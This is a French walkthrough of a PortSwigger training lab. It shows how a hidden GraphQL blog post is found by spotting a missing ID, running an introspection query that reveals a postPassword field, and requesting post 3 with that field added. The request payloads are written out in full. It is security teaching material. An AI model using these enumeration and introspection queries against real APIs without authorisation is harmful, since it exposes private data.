---
icon: diagram-project
---

# Accès à des posts GraphQL privés

### Accessing private GraphQL posts

{% embed url="https://portswigger.net/web-security/graphql/lab-graphql-reading-private-posts" %}

#### Objectif du lab

La page du blog contient un article **caché** (non listé) qui renferme un **mot de passe secret**. Pour valider le lab, il faut **retrouver ce post privé** puis **soumettre le mot de passe**.

### 1) Reconnaissance du trafic GraphQL

En arrivant sur la page principale du blog, on observe (via l’onglet **Network** ou **Burp**) une requête GraphQL envoyée en arrière-plan :

* Endpoint : `POST /graphql/v1`
* Opération : `getBlogSummaries`

<figure><img src="../../.gitbook/assets/{EB412B60-B633-49D1-86BA-53EC78F6A3F7}.png" alt=""><figcaption></figcaption></figure>

Exemple de requête interceptée :

{% code overflow="wrap" expandable="true" %}
```graphql
{
  "query": "\nquery getBlogSummaries {\n    getAllBlogPosts {\n        image\n        title\n        summary\n        id\n    }\n}",
  "operationName": "getBlogSummaries"
}
```
{% endcode %}

Cette query retourne les posts visibles et leurs `id`. On remarque que la liste contient les pages/posts **1, 2, 4 et 5**, mais qu’il **manque l’ID 3** → très bon indicateur d’un post **privé / caché**.

<figure><img src="../../.gitbook/assets/{0E2CA78B-2D08-49FF-B002-E2652D6856CF}.png" alt=""><figcaption></figcaption></figure>

#### 2) Récupération d’un post par ID

Quand on ouvre un article, l’application envoie une autre query qui récupère le contenu complet à partir de l’ID :

```graphql
{
  "query": "\n    query getBlogPost($id: Int!) {\n        getBlogPost(id: $id) {\n            image\n            title\n            author\n            date\n            paragraphs\n        }\n    }",
  "operationName": "getBlogPost",
  "variables": {
    "id": 2
  }
}
```

Cela confirme qu’on peut **énumérer** des posts en modifiant `variables.id`.

#### 3) Introspection pour découvrir le schéma

<figure><img src="../../.gitbook/assets/{558A8362-702C-42E2-8F59-9D0688737640}.png" alt=""><figcaption></figcaption></figure>

Pour voir toutes les propriétés disponibles, on utilise l’**Introspection Query** (ex. via **InQL**, **GraphQL tab**, ou un payload standard) :

```graphql
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}gra
```

Réponse : **200 OK**, très volumineuse (plus de 1000 lignes).

<figure><img src="../../.gitbook/assets/{3A6E2487-642B-428F-99DF-CD12076F0C86}.png" alt=""><figcaption></figcaption></figure>

En l’analysant, on découvre un champ intéressant : **`postPassword`**.

<figure><img src="../../.gitbook/assets/{7419BEF8-C00F-4996-BB47-E5349B5C3D35}.png" alt=""><figcaption></figcaption></figure>

### 4) Extraction du post caché (ID 3)

On relance `getBlogPost` en ajoutant le champ `postPassword`, puis on cible l’ID manquant (**3**) :

```graphql
    query getBlogPost($id: Int!) {
        getBlogPost(id: $id) {
            image
            title
            author
            date
            paragraphs
            postPassword
        }
    }
```

Variables :

```json
{
    "id":3
}
```

<figure><img src="../../.gitbook/assets/{016514D7-BD55-4469-B1C8-9136E8E8CBEC}.png" alt=""><figcaption></figcaption></figure>

Résultat : la réponse contient directement la valeur de **`postPassword`** → c’est le **mot de passe secret** à soumettre dans la bannière du lab.

<figure><img src="../../.gitbook/assets/{13372169-4EF1-400C-8588-57AF325394FB}.png" alt=""><figcaption></figcaption></figure>
